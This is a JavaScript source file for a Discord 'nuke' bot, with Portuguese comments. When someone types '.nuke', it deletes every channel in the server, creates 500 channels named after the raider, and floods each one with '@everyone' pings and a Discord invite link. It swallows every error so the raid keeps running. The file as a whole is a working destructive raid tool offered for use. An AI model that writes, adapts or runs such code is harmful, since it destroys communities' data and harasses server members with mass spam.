const { Client, GatewayIntentBits, Options, ChannelType } = require("discord.js");

// Puxa o token das Environment Variables da Render (mais seguro)
const token = process.env.TOKEN;

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds, 
    GatewayIntentBits.GuildMessages, 
    GatewayIntentBits.MessageContent
  ],
  makeCache: Options.cacheWithLimits({ 
    MessageManager: 0, 
    GuildMemberManager: 0 
  })
});

client.once("ready", () => {
  console.log(`Bot Turbo Online: ${client.user.tag}`);
});

client.on("messageCreate", async (message) => {
  if (message.author.bot || message.content !== ".nuke") return;

  const guild = message.guild;
  console.log(`Iniciando raid no servidor: ${guild.name}`);

  try {
    const channels = await guild.channels.fetch();
    await Promise.all(channels.map(c => c.delete().catch(() => {})));

    for (let i = 0; i < 500; i += 10) {
      const batch = [];
      for (let j = 0; j < 10; j++) {
        if (i + j >= 500) break;
        batch.push(guild.channels.create({ 
          name: `raid-by-uisque-${i + j + 1}`, 
          type: ChannelType.GuildText 
        }).then(c => {
          for(let k = 0; k < 5; k++) {
            c.send("@everyone raid by uisque https://discord.gg/QEP9mWBud").catch(() => {});
          }
        }).catch(() => {}));
      }
      await Promise.all(batch);
      await new Promise(r => setTimeout(r, 150));
    }
  } catch (err) {
    console.error("Erro durante a raid:", err);
  }
});

client.login(token).catch(err => console.error("Falha ao logar:", err));
